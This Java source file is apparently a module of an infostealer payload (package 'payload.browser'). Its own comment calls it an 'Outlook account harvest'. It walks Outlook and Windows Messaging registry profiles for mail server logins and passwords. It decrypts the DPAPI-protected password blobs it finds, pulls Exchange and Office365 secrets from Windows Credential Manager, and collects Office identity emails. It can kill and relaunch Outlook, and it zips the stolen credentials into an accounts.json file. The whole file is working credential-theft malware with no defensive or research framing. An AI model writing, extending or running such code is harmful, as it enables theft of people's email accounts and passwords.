package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.TreeMap;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import com.sun.jna.platform.win32.Advapi32Util;
import com.sun.jna.platform.win32.Crypt32Util;
import com.sun.jna.platform.win32.WinReg;

import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.Json;

/**
 * Outlook / Windows Messaging account harvest:
 * <ul>
 *   <li>HKCU Outlook Profiles — POP3/IMAP/SMTP/NNTP/HTTPMail + DPAPI passwords</li>
 *   <li>Windows Credential Manager — Exchange / Office365 / Outlook SSO secrets</li>
 *   <li>Office Identity identities (email list)</li>
 * </ul>
 * Modern M365 often has empty {@code protocols} in registry — passwords live in CredMan.
 * Output: {@code accounts.json} for {@code clients/Outlook/}.
 */
final class OutlookEmailExport {

    private static final String LOG = "outlook-mail";

    /** Outlook "Identity" / account settings container under each profile. */
    private static final String ACCOUNT_GUID = "9375CFF0413111d3B88A00104B2A6676";

    private static final List<ProfileRoot> PROFILE_ROOTS = List.of(
            new ProfileRoot(
                    "Windows Messaging",
                    "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows Messaging Subsystem\\Profiles"),
            new ProfileRoot("Outlook 12.0", "Software\\Microsoft\\Office\\12.0\\Outlook\\Profiles"),
            new ProfileRoot("Outlook 14.0", "Software\\Microsoft\\Office\\14.0\\Outlook\\Profiles"),
            new ProfileRoot("Outlook 15.0", "Software\\Microsoft\\Office\\15.0\\Outlook\\Profiles"),
            new ProfileRoot("Outlook 16.0", "Software\\Microsoft\\Office\\16.0\\Outlook\\Profiles"));

    private static final String[] PROTOCOLS = {"smtp", "pop3", "imap", "nntp", "httpmail"};

    private OutlookEmailExport() {}

    private record ProfileRoot(String source, String registryPath) {}

    private record ProtoInfo(
            String server, String port, String user, String password, boolean encrypted, String ssl) {}

    private record Account(
            String source,
            String profile,
            String email,
            String displayName,
            String accountName,
            Map<String, ProtoInfo> protocols,
            Map<String, String> extraSecrets,
            String registryPath) {}

    private record CredRow(
            String target, String username, String password, String source, String blobBase64) {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    static boolean exists() {
        for (ProfileRoot root : PROFILE_ROOTS) {
            try {
                if (Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, root.registryPath())) {
                    String[] profiles = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, root.registryPath());
                    if (profiles != null && profiles.length > 0) {
                        return true;
                    }
                }
            } catch (Exception ignored) {
                /* ignore */
            }
        }
        // Outlook data folder / Office Identity even without classic Profiles keys
        String local = System.getenv("LOCALAPPDATA");
        if (local != null && !local.isBlank()) {
            Path office = Path.of(local, "Microsoft", "Outlook");
            if (Files.isDirectory(office)) {
                return true;
            }
        }
        try {
            for (String ver : List.of("16.0", "15.0")) {
                String idRoot = "Software\\Microsoft\\Office\\" + ver + "\\Common\\Identity\\Identities";
                if (Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, idRoot)) {
                    String[] kids = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, idRoot);
                    if (kids != null && kids.length > 0) {
                        return true;
                    }
                }
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        return false;
    }

    static void killOutlook() {
        for (String exe : List.of("OUTLOOK.EXE", "olk.exe", "HxOutlook.exe")) {
            ChromeProcessKill.killProcess(exe);
        }
    }

    static boolean wasRunning() {
        return ChromeProcessKill.isRunning("OUTLOOK.EXE")
                || ChromeProcessKill.isRunning("outlook.exe")
                || ChromeProcessKill.isRunning("olk.exe");
    }

    static void restartOutlook() {
        Path exe = findOutlookExe();
        if (exe != null && ChromeProcessKill.launchDetached(exe)) {
            DevLog.info(LOG, "restarted Outlook → " + exe);
            return;
        }
        if (ChromeProcessKill.launchShell("outlook.exe")) {
            DevLog.info(LOG, "restarted Outlook via shell");
        } else {
            DevLog.warn(LOG, "Outlook restart failed");
        }
    }

    private static Path findOutlookExe() {
        String[] roots = {
            System.getenv("ProgramFiles"),
            System.getenv("ProgramFiles(x86)")
        };
        String[] rel = {
            "Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
            "Microsoft Office\\Office16\\OUTLOOK.EXE",
            "Microsoft Office\\root\\Office15\\OUTLOOK.EXE",
            "Microsoft Office\\Office15\\OUTLOOK.EXE",
            "Microsoft Office\\Office14\\OUTLOOK.EXE"
        };
        for (String root : roots) {
            if (root == null || root.isBlank()) {
                continue;
            }
            for (String r : rel) {
                Path p = Path.of(root, r);
                if (Files.isRegularFile(p)) {
                    return p;
                }
            }
        }
        return null;
    }

    static ZipResult collect(Path outZip) {
        List<Account> accounts = new ArrayList<>();
        List<String> sources = new ArrayList<>();
        List<CredRow> creds = new ArrayList<>();
        List<String> identities = new ArrayList<>();

        for (ProfileRoot root : PROFILE_ROOTS) {
            try {
                if (!Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, root.registryPath())) {
                    continue;
                }
                sources.add(root.source() + " (" + root.registryPath() + ")");
                accounts.addAll(scanRoot(root));
            } catch (Exception e) {
                DevLog.warn(LOG, root.source() + ": " + e.getMessage());
            }
        }

        // Also scan legacy OMI Account Manager
        try {
            String omi = "Software\\Microsoft\\Office\\Outlook\\OMI Account Manager\\Accounts";
            if (Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, omi)) {
                sources.add("OMI Account Manager");
                accounts.addAll(scanAccountContainer("OMI", "default", omi));
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "OMI: " + e.getMessage());
        }

        try {
            identities.addAll(scanOfficeIdentities());
            if (!identities.isEmpty()) {
                sources.add("Office Identity (" + identities.size() + ")");
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "identity: " + e.getMessage());
        }

        // Exchange / M365 passwords live in Credential Manager, not SMTP registry keys
        try {
            List<String> knownEmails = new ArrayList<>();
            for (Account a : accounts) {
                if (a.email() != null && a.email().contains("@")) {
                    knownEmails.add(a.email());
                }
            }
            for (String id : identities) {
                int sp = id.indexOf(' ');
                String em = sp > 0 ? id.substring(0, sp) : id;
                if (em.contains("@")) {
                    knownEmails.add(em);
                }
            }
            for (WindowsCredentialHarvest.Entry e : WindowsCredentialHarvest.collectMailRelated(knownEmails)) {
                creds.add(new CredRow(
                        e.target(),
                        e.username(),
                        e.password(),
                        e.source(),
                        e.blobBase64() == null ? "" : e.blobBase64()));
            }
            if (!creds.isEmpty()) {
                sources.add("Credential Manager (" + creds.size() + ")");
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "credman: " + e.getMessage());
        }

        List<Account> unique = dedupe(accounts);
        int secretCount = countSecrets(unique, creds);
        if (unique.isEmpty() && creds.isEmpty() && identities.isEmpty()) {
            boolean found = !sources.isEmpty() || exists();
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "outlook",
                            "Outlook",
                            found,
                            0,
                            0,
                            String.join("; ", sources),
                            found ? "no email accounts / passwords found" : "Outlook not found"));
        }

        try {
            String json = buildAccountsJson(unique, creds, identities);
            byte[] jsonBytes = json.getBytes(StandardCharsets.UTF_8);
            Files.createDirectories(outZip.getParent());
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                zos.setMethod(ZipOutputStream.STORED);
                putStored(zos, "accounts.json", jsonBytes);
            }
            DevLog.info(LOG, "accounts=" + unique.size()
                    + " creds=" + creds.size()
                    + " secrets=" + secretCount
                    + " → " + outZip);
            int files = Math.max(1, unique.size() + creds.size());
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "outlook",
                            "Outlook",
                            true,
                            files,
                            jsonBytes.length,
                            String.join("; ", sources),
                            ""));
        } catch (Exception e) {
            DevLog.error(LOG, "zip failed: " + e.getMessage());
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return failZip(String.join("; ", sources), e.getMessage());
        }
    }

    private static int countSecrets(List<Account> accounts, List<CredRow> creds) {
        int n = 0;
        for (Account a : accounts) {
            for (ProtoInfo p : a.protocols().values()) {
                if (p.password() != null && !p.password().isBlank()) {
                    n++;
                }
            }
            n += a.extraSecrets().size();
        }
        for (CredRow c : creds) {
            if ((c.password() != null && !c.password().isBlank())
                    || (c.blobBase64() != null && !c.blobBase64().isBlank())) {
                n++;
            }
        }
        return n;
    }

    /** Office Identity emails under Common\\Identity\\Identities. */
    private static List<String> scanOfficeIdentities() {
        List<String> out = new ArrayList<>();
        for (String ver : List.of("16.0", "15.0", "14.0")) {
            String root = "Software\\Microsoft\\Office\\" + ver + "\\Common\\Identity\\Identities";
            try {
                if (!Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, root)) {
                    continue;
                }
                String[] kids = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, root);
                if (kids == null) {
                    continue;
                }
                for (String kid : kids) {
                    Map<String, Object> vals =
                            Advapi32Util.registryGetValues(WinReg.HKEY_CURRENT_USER, root + "\\" + kid);
                    if (vals == null) {
                        continue;
                    }
                    Map<String, Object> lower = new TreeMap<>(String.CASE_INSENSITIVE_ORDER);
                    lower.putAll(vals);
                    String email = firstString(lower, "EmailAddress", "Email", "ProviderId", "SignInName");
                    if (!email.isBlank() && email.contains("@")) {
                        out.add(email + " (Office " + ver + ")");
                    }
                }
            } catch (Exception e) {
                DevLog.warn(LOG, "identity " + ver + ": " + e.getMessage());
            }
        }
        return out;
    }

    private static ZipResult failZip(String path, String err) {
        return new ZipResult(
                false,
                null,
                new ClientAppInfo(
                        "outlook",
                        "Outlook",
                        path != null && !path.isBlank(),
                        0,
                        0,
                        path == null ? "" : path,
                        err == null ? "error" : err));
    }

    private static List<Account> scanRoot(ProfileRoot root) {
        List<Account> out = new ArrayList<>();
        String[] profiles;
        try {
            profiles = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, root.registryPath());
        } catch (Exception e) {
            return out;
        }
        if (profiles == null) {
            return out;
        }
        for (String profile : profiles) {
            if (profile == null || profile.isBlank()) {
                continue;
            }
            String accountRoot = root.registryPath() + "\\" + profile + "\\" + ACCOUNT_GUID;
            try {
                if (!Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, accountRoot)) {
                    continue;
                }
                out.addAll(scanAccountContainer(root.source(), profile, accountRoot));
            } catch (Exception e) {
                DevLog.warn(LOG, root.source() + "/" + profile + ": " + e.getMessage());
            }
        }
        return out;
    }

    private static List<Account> scanAccountContainer(String source, String profile, String containerPath) {
        List<Account> out = new ArrayList<>();
        // Container itself may hold values (rare) + numbered/GUID subkeys for each account
        try {
            Account self = readAccount(source, profile, containerPath);
            if (self != null && isUseful(self)) {
                out.add(self);
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        String[] kids;
        try {
            kids = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, containerPath);
        } catch (Exception e) {
            return out;
        }
        if (kids == null) {
            return out;
        }
        for (String kid : kids) {
            if (kid == null || kid.isBlank()) {
                continue;
            }
            String path = containerPath + "\\" + kid;
            try {
                Account acc = readAccount(source, profile, path);
                if (acc != null && isUseful(acc)) {
                    out.add(acc);
                }
            } catch (Exception e) {
                DevLog.warn(LOG, "account " + kid + ": " + e.getMessage());
            }
        }
        return out;
    }

    private static Account readAccount(String source, String profile, String keyPath) {
        Map<String, Object> values;
        try {
            values = Advapi32Util.registryGetValues(WinReg.HKEY_CURRENT_USER, keyPath);
        } catch (Exception e) {
            return null;
        }
        if (values == null || values.isEmpty()) {
            return null;
        }
        // Normalize keys for case-insensitive lookup
        Map<String, Object> lower = new TreeMap<>(String.CASE_INSENSITIVE_ORDER);
        lower.putAll(values);

        String email = firstString(lower, "Email", "Email Address", "EmailAddress", "Account Name",
                "IMAP User", "POP3 User", "SMTP User", "HTTPMail User Name", "NNTP User Name");
        String display = firstString(lower, "Display Name", "SMTP Display Name", "Account Name");
        String accountName = firstString(lower, "Account Name", "Display Name");

        Map<String, ProtoInfo> protocols = new LinkedHashMap<>();
        for (String proto : PROTOCOLS) {
            ProtoInfo info = readProtocol(lower, proto);
            if (info != null) {
                protocols.put(proto, info);
            }
        }
        // Exchange / EAS (modern Outlook often has no POP/IMAP/SMTP keys)
        ProtoInfo exchange = readExchange(lower);
        if (exchange != null) {
            protocols.put("exchange", exchange);
        }
        ProtoInfo eas = readEas(lower);
        if (eas != null) {
            protocols.put("eas", eas);
        }

        // Any leftover *Password* / *Pass* values not covered by protocol tables
        Map<String, String> extra = scanExtraSecrets(lower, protocols);

        // If we only have an email with no protocol servers, still keep when password-like values exist
        if (email.isBlank() && display.isBlank() && protocols.isEmpty() && extra.isEmpty()) {
            return null;
        }
        if (email.isBlank()) {
            // Prefer first protocol user
            for (ProtoInfo p : protocols.values()) {
                if (p.user() != null && !p.user().isBlank()) {
                    email = p.user();
                    break;
                }
            }
        }

        return new Account(source, profile, email, display, accountName, protocols, extra, keyPath);
    }

    /** Catch IMAP Password2 / Exchange Password / generic REG_BINARY secrets. */
    private static Map<String, String> scanExtraSecrets(
            Map<String, Object> values, Map<String, ProtoInfo> protocols) {
        Map<String, String> out = new LinkedHashMap<>();
        Set<String> already = new LinkedHashSet<>();
        for (ProtoInfo p : protocols.values()) {
            if (p.password() != null && !p.password().isBlank()) {
                already.add(p.password());
            }
        }
        for (Map.Entry<String, Object> e : values.entrySet()) {
            String name = e.getKey();
            if (name == null) {
                continue;
            }
            String nl = name.toLowerCase(Locale.ROOT);
            boolean passLike = nl.contains("password")
                    || nl.endsWith(" pass")
                    || nl.endsWith("pass")
                    || nl.contains("passwd")
                    || nl.contains("secret")
                    || nl.contains("token");
            if (!passLike) {
                continue;
            }
            // Skip pure protocol keys already decoded into protocols{}
            if (nl.startsWith("smtp ") || nl.startsWith("pop3 ") || nl.startsWith("imap ")
                    || nl.startsWith("nntp ") || nl.startsWith("httpmail ")) {
                // still try Password2 variants
                if (!nl.contains("password2") && !nl.contains("password 2")) {
                    continue;
                }
            }
            PassResult pr = decodeRawPassword(e.getValue());
            if (pr == null || pr.value().isBlank() || already.contains(pr.value())) {
                continue;
            }
            out.put(name, pr.value());
            already.add(pr.value());
        }
        return out;
    }

    private static PassResult decodeRawPassword(Object raw) {
        if (raw == null) {
            return null;
        }
        if (raw instanceof byte[] bytes) {
            if (bytes.length == 0) {
                return null;
            }
            String dec = decryptOutlookPassword(bytes);
            if (!dec.isBlank()) {
                return new PassResult(dec, true);
            }
            return null;
        }
        if (raw instanceof String s && !s.isBlank()) {
            return new PassResult(s.trim(), false);
        }
        if (raw instanceof char[] chars && chars.length > 0) {
            return new PassResult(new String(chars).trim(), false);
        }
        return null;
    }

    private static ProtoInfo readExchange(Map<String, Object> values) {
        String server = firstString(values,
                "Exchange Server", "ExchangeServer", "Exchange Mailbox Server",
                "Microsoft Exchange Server", "Home Server", "RPC Server");
        String user = firstString(values,
                "Exchange Mailbox", "Exchange User", "User Email", "Email",
                "Account Name", "User Name");
        String mailbox = firstString(values, "Exchange Mailbox", "Mailbox Name");
        PassResult pass = firstPassword(values,
                "Exchange Password", "ExchangePassword", "Password", "Password2");
        if (server.isBlank() && mailbox.isBlank() && (pass == null || pass.value().isBlank())) {
            // Still useful if we have email-only Exchange account markers
            String type = firstString(values, "Account Type", "AccountType", "Type");
            if (type == null) {
                type = "";
            }
            String tl = type.toLowerCase(Locale.ROOT);
            if (!tl.contains("exchange") && !tl.contains("mapi") && !tl.contains("office")) {
                return null;
            }
        }
        if (server.isBlank() && user.isBlank() && mailbox.isBlank()
                && (pass == null || pass.value().isBlank())) {
            return null;
        }
        String u = !user.isBlank() ? user : mailbox;
        return new ProtoInfo(
                server.isBlank() ? mailbox : server,
                "",
                u,
                pass == null ? "" : pass.value(),
                pass != null && pass.encrypted(),
                "");
    }

    private static ProtoInfo readEas(Map<String, Object> values) {
        String server = firstString(values,
                "EAS Server", "EASServer", "ActiveSync Server", "HTTPMail Server");
        String user = firstString(values,
                "EAS User", "EAS User Name", "HTTPMail User Name", "Email");
        PassResult pass = firstPassword(values,
                "EAS Password", "EASPassword", "HTTPMail Password", "Password", "Password2");
        if (server.isBlank() && user.isBlank() && (pass == null || pass.value().isBlank())) {
            return null;
        }
        return new ProtoInfo(
                server,
                firstString(values, "EAS Port", "HTTPMail Port"),
                user,
                pass == null ? "" : pass.value(),
                pass != null && pass.encrypted(),
                firstString(values, "EAS Use SSL", "HTTPMail Use SSL"));
    }

    private static ProtoInfo readProtocol(Map<String, Object> values, String proto) {
        String tag = proto.toUpperCase(Locale.ROOT);
        // HTTPMail uses slightly different labels
        String[] serverKeys;
        String[] userKeys;
        String[] passKeys;
        String[] portKeys;
        String[] sslKeys;
        if ("httpmail".equals(proto)) {
            serverKeys = new String[] {"HTTPMail Server", "HTTP Server", "HTTPMailServer"};
            userKeys = new String[] {"HTTPMail User Name", "HTTPMail User", "HTTP User Name", "HTTPMailUserName"};
            passKeys = new String[] {"HTTPMail Password", "HTTP Password", "HTTPMailPassword"};
            portKeys = new String[] {"HTTPMail Port", "HTTP Port"};
            sslKeys = new String[] {"HTTPMail Use SSL", "HTTP Use SSL", "HTTPMail SSL"};
        } else if ("nntp".equals(proto)) {
            serverKeys = new String[] {"NNTP Server", "NNTPServer"};
            userKeys = new String[] {"NNTP User Name", "NNTP User", "NNTPUserName"};
            passKeys = new String[] {"NNTP Password", "NNTPPassword"};
            portKeys = new String[] {"NNTP Port", "NNTPPort"};
            sslKeys = new String[] {"NNTP Use SSL", "NNTP SSL"};
        } else {
            serverKeys = new String[] {
                tag + " Server", tag + "Server", tag + " Addr", tag + " Address", tag + " Host"
            };
            userKeys = new String[] {
                tag + " User", tag + " User Name", tag + "User", tag + " Username", tag + "UserName"
            };
            // Password2 = older Outlook Express / some Office builds
            passKeys = new String[] {
                tag + " Password",
                tag + "Password",
                tag + " Password2",
                tag + "Password2",
                tag + " Pass",
                tag + "Pass"
            };
            portKeys = new String[] {tag + " Port", tag + "Port"};
            sslKeys = new String[] {tag + " Use SSL", tag + " SSL", tag + "UseSSL", "Secure " + tag};
        }

        String server = firstString(values, serverKeys);
        String user = firstString(values, userKeys);
        String port = firstString(values, portKeys);
        if (port.isBlank()) {
            port = firstIntAsString(values, portKeys);
        }
        String ssl = firstString(values, sslKeys);
        if (ssl.isBlank()) {
            ssl = firstIntAsString(values, sslKeys);
        }

        PassResult pass = firstPassword(values, passKeys);
        if (server.isBlank() && user.isBlank() && (pass == null || pass.value().isBlank())) {
            return null;
        }
        return new ProtoInfo(
                server,
                port,
                user,
                pass == null ? "" : pass.value(),
                pass != null && pass.encrypted(),
                ssl);
    }

    private record PassResult(String value, boolean encrypted) {}

    private static PassResult firstPassword(Map<String, Object> values, String... keys) {
        for (String key : keys) {
            Object raw = values.get(key);
            if (raw == null) {
                continue;
            }
            if (raw instanceof byte[] bytes) {
                if (bytes.length == 0) {
                    continue;
                }
                String dec = decryptOutlookPassword(bytes);
                if (!dec.isBlank()) {
                    return new PassResult(dec, true);
                }
                // Keep hex hint if undecryptable
                return new PassResult("", true);
            }
            if (raw instanceof String s && !s.isBlank()) {
                return new PassResult(s.trim(), false);
            }
            if (raw instanceof char[] chars && chars.length > 0) {
                return new PassResult(new String(chars).trim(), false);
            }
        }
        return null;
    }

    /**
     * Outlook stores DPAPI blobs with a small leading header (usually 1 byte).
     * Try several skip offsets + UTF-16LE / UTF-8 decode.
     */
    static String decryptOutlookPassword(byte[] data) {
        if (data == null || data.length < 2) {
            return "";
        }
        for (int skip : new int[] {1, 0, 2, 3, 4}) {
            if (data.length <= skip) {
                continue;
            }
            byte[] slice = Arrays.copyOfRange(data, skip, data.length);
            try {
                byte[] plain = Crypt32Util.cryptUnprotectData(slice);
                String s = decodePasswordBytes(plain);
                if (!s.isBlank()) {
                    return s;
                }
            } catch (Exception ignored) {
                /* try next */
            }
        }
        // Some builds store without header but with Unicode already
        try {
            byte[] plain = Crypt32Util.cryptUnprotectData(data);
            return decodePasswordBytes(plain);
        } catch (Exception ignored) {
            return "";
        }
    }

    private static String decodePasswordBytes(byte[] plain) {
        if (plain == null || plain.length == 0) {
            return "";
        }
        String utf16 = new String(plain, StandardCharsets.UTF_16LE).replace("\u0000", "").trim();
        if (isMostlyPrintable(utf16)) {
            return utf16;
        }
        String utf8 = new String(plain, StandardCharsets.UTF_8).replace("\u0000", "").trim();
        if (isMostlyPrintable(utf8)) {
            return utf8;
        }
        // Strip trailing nulls manually for odd encodings
        int end = plain.length;
        while (end > 0 && plain[end - 1] == 0) {
            end--;
        }
        if (end <= 0) {
            return "";
        }
        utf16 = new String(plain, 0, end, StandardCharsets.UTF_16LE).trim();
        return isMostlyPrintable(utf16) ? utf16 : "";
    }

    private static boolean isMostlyPrintable(String s) {
        if (s == null || s.isBlank() || s.length() > 512) {
            return false;
        }
        int bad = 0;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c < 0x20 && c != '\t' && c != '\n' && c != '\r') {
                bad++;
            }
            if (c == 0xFFFD) {
                bad++;
            }
        }
        return bad * 4 < s.length();
    }

    private static boolean isUseful(Account a) {
        if (a == null) {
            return false;
        }
        if (a.email() != null && a.email().contains("@")) {
            return true;
        }
        if (a.extraSecrets() != null && !a.extraSecrets().isEmpty()) {
            return true;
        }
        for (ProtoInfo p : a.protocols().values()) {
            if ((p.server() != null && !p.server().isBlank())
                    || (p.password() != null && !p.password().isBlank())
                    || (p.user() != null && p.user().contains("@"))) {
                return true;
            }
        }
        return false;
    }

    private static List<Account> dedupe(List<Account> accounts) {
        Set<String> seen = new LinkedHashSet<>();
        List<Account> out = new ArrayList<>();
        for (Account a : accounts) {
            String key = (a.source() + "|" + a.profile() + "|" + a.email() + "|" + a.protocols().keySet())
                    .toLowerCase(Locale.ROOT);
            // Stronger: include servers
            StringBuilder sb = new StringBuilder(key);
            for (Map.Entry<String, ProtoInfo> e : a.protocols().entrySet()) {
                sb.append('|').append(e.getKey()).append('=').append(e.getValue().server());
            }
            if (seen.add(sb.toString())) {
                out.add(a);
            }
        }
        return out;
    }

    private static String firstString(Map<String, Object> values, String... keys) {
        for (String key : keys) {
            Object raw = values.get(key);
            if (raw == null) {
                continue;
            }
            if (raw instanceof String s && !s.isBlank()) {
                return s.trim();
            }
            if (raw instanceof byte[] bytes && bytes.length > 0) {
                // REG_SZ sometimes comes as bytes (UTF-16LE)
                String s = new String(bytes, StandardCharsets.UTF_16LE).replace("\u0000", "").trim();
                if (!s.isBlank() && isMostlyPrintable(s)) {
                    return s;
                }
                s = new String(bytes, StandardCharsets.UTF_8).replace("\u0000", "").trim();
                if (!s.isBlank() && isMostlyPrintable(s)) {
                    return s;
                }
            }
            if (raw instanceof char[] chars && chars.length > 0) {
                return new String(chars).trim();
            }
        }
        return "";
    }

    private static String firstIntAsString(Map<String, Object> values, String... keys) {
        for (String key : keys) {
            Object raw = values.get(key);
            if (raw instanceof Integer i) {
                return String.valueOf(i);
            }
            if (raw instanceof Long l) {
                return String.valueOf(l);
            }
        }
        return "";
    }

    private static String buildAccountsJson(
            List<Account> accounts, List<CredRow> creds, List<String> identities) {
        StringBuilder sb = new StringBuilder(2048);
        sb.append('{');
        sb.append(Json.longField("updatedAt", System.currentTimeMillis())).append(',');
        sb.append(Json.intField("count", accounts.size())).append(',');
        sb.append(Json.intField("credentialCount", creds.size())).append(',');
        sb.append("\"accounts\":[");
        for (int i = 0; i < accounts.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            Account a = accounts.get(i);
            sb.append('{');
            sb.append(Json.stringField("source", a.source())).append(',');
            sb.append(Json.stringField("profile", a.profile())).append(',');
            sb.append(Json.stringField("email", nullToEmpty(a.email()))).append(',');
            sb.append(Json.stringField("displayName", nullToEmpty(a.displayName()))).append(',');
            sb.append(Json.stringField("accountName", nullToEmpty(a.accountName()))).append(',');
            sb.append(Json.stringField("registryPath", nullToEmpty(a.registryPath()))).append(',');
            sb.append("\"protocols\":{");
            boolean first = true;
            for (Map.Entry<String, ProtoInfo> e : a.protocols().entrySet()) {
                if (!first) {
                    sb.append(',');
                }
                first = false;
                ProtoInfo p = e.getValue();
                sb.append('"').append(Json.escape(e.getKey())).append("\":{");
                sb.append(Json.stringField("server", nullToEmpty(p.server()))).append(',');
                sb.append(Json.stringField("port", nullToEmpty(p.port()))).append(',');
                sb.append(Json.stringField("user", nullToEmpty(p.user()))).append(',');
                sb.append(Json.stringField("password", nullToEmpty(p.password()))).append(',');
                sb.append(Json.boolField("encrypted", p.encrypted())).append(',');
                sb.append(Json.stringField("ssl", nullToEmpty(p.ssl())));
                sb.append('}');
            }
            sb.append("},\"extraSecrets\":{");
            first = true;
            for (Map.Entry<String, String> e : a.extraSecrets().entrySet()) {
                if (!first) {
                    sb.append(',');
                }
                first = false;
                sb.append('"').append(Json.escape(e.getKey())).append("\":");
                sb.append('"').append(Json.escape(nullToEmpty(e.getValue()))).append('"');
            }
            sb.append("}}");
        }
        sb.append("],\"credentials\":[");
        for (int i = 0; i < creds.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            CredRow c = creds.get(i);
            sb.append('{');
            sb.append(Json.stringField("target", nullToEmpty(c.target()))).append(',');
            sb.append(Json.stringField("username", nullToEmpty(c.username()))).append(',');
            sb.append(Json.stringField("password", nullToEmpty(c.password()))).append(',');
            sb.append(Json.stringField("source", nullToEmpty(c.source()))).append(',');
            sb.append(Json.stringField("blobBase64", nullToEmpty(c.blobBase64())));
            sb.append('}');
        }
        sb.append("],\"identities\":[");
        for (int i = 0; i < identities.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            sb.append('"').append(Json.escape(identities.get(i))).append('"');
        }
        sb.append("]}");
        return sb.toString();
    }

    private static String nullToEmpty(String s) {
        return s == null ? "" : s;
    }

    private static void putStored(ZipOutputStream zos, String name, byte[] data) throws IOException {
        ZipEntry entry = new ZipEntry(name);
        entry.setMethod(ZipEntry.STORED);
        entry.setSize(data.length);
        entry.setCompressedSize(data.length);
        CRC32 crc = new CRC32();
        crc.update(data);
        entry.setCrc(crc.getValue());
        zos.putNextEntry(entry);
        zos.write(data);
        zos.closeEntry();
    }
}
